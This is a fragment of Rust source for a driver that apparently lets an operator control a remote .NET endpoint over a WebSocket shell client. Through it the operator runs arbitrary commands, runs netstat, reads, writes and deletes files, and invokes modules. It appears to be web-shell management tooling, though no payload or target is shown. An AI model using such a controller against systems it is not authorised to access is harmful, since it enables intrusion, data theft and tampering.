                .get("permission")
                .and_then(|v| v.as_str())
                .filter(|s| !s.trim().is_empty())
                .map(str::to_string);
            entries.push(FileEntry {
                name: e
                    .get("name")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string(),
                path: e
                    .get("path")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string(),
                is_dir: e
                    .get("dir")
                    .or_else(|| e.get("isDir"))
                    .and_then(|v| v.as_bool())
                    .unwrap_or(false),
                size: e.get("size").and_then(|v| v.as_u64()).unwrap_or(0),
                modified_at,
                modified,
                permission,
            });
        }
    }
    entries
}

#[async_trait::async_trait]
impl RuntimeDriver for DotnetWsDriver {
    async fn execute(&self, client: &ShellClient, op: Operation) -> Result<OperationResult> {
        match op {
            Operation::Test | Operation::Info => {
                let data = self.ping(client).await?;
                Ok(OperationResult::Basic(basics_from_ping(&data)))
            }
            Operation::Cmd { command } => {
                let data = self
                    .call(client, "cmd", "cmdexec", "exec", json!({"cmd": command}))
                    .await?;
                let exit_code = data.get("exitCode").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
                let stdout = decode_cmd_output(client, &data);
                Ok(OperationResult::Cmd { exit_code, stdout })
            }
            Operation::Netstat => {
                let data = self
                    .call(
                        client,
                        "netstat",
                        "cmdexec",
                        "exec",
                        json!({"cmd": "netstat -an"}),
                    )
                    .await?;
                Ok(OperationResult::Text {
                    text: decode_cmd_output(client, &data),
                })
            }
            Operation::FileList { path } => {
                let data = self
                    .call(client, "fl", "fileman", "list", json!({"path": path}))
                    .await?;
                Ok(OperationResult::Files(parse_file_entries(&data)))
            }
            Operation::FileRead { path } => {
                let data = self
                    .call(client, "fr", "fileman", "read", json!({"path": path}))
                    .await?;
                let data_b64 = data
                    .get("data_b64")
                    .and_then(|v| v.as_str())
                    .unwrap_or("")
                    .to_string();
                Ok(OperationResult::FileData { data_b64 })
            }
            Operation::FileWrite { path, data_b64 } => {
                let _ = b64_decode(&data_b64)?;
                self.call(
                    client,
                    "fw",
                    "fileman",
                    "write",
                    json!({"path": path, "data_b64": data_b64}),
                )
                .await?;
                Ok(OperationResult::Ok)
            }
            Operation::FileMkdir { path } => {
                self.call(client, "fm", "fileman", "mkdir", json!({"path": path}))
                    .await?;
                Ok(OperationResult::Ok)
            }
            Operation::FileDelete { path } => {
                self.call(client, "fd", "fileman", "delete", json!({"path": path}))
                    .await?;
                Ok(OperationResult::Ok)
            }
            Operation::ModuleInvoke {
                module,
                params_json,
            } => {
                let value: Value = if params_json.trim().is_empty() {
                    json!({})
                } else {
                    serde_json::from_str(&params_json).map_err(|e| {
                        WsError::Validation(format!("invalid module params_json: {e}"))
                    })?
                };
                let (method, args) = if let Some(obj) = value.as_object() {
                    let method = obj
                        .get("method")
                        .and_then(|v| v.as_str())
                        .unwrap_or("handle")
                        .to_string();
                    let args = obj.get("args").cloned().unwrap_or_else(|| {
                        let mut rest = obj.clone();
                        rest.remove("method");
                        Value::Object(rest)
                    });
                    (method, args)
                } else if value.is_null() {
                    ("handle".to_string(), json!({}))
                } else {
                    ("handle".to_string(), json!({"value": value}))
                };
                let data = self.call(client, "mod", &module, &method, args).await?;
                Ok(OperationResult::Json {
                    json: data.to_string(),
                })
            }
        }
    }
}
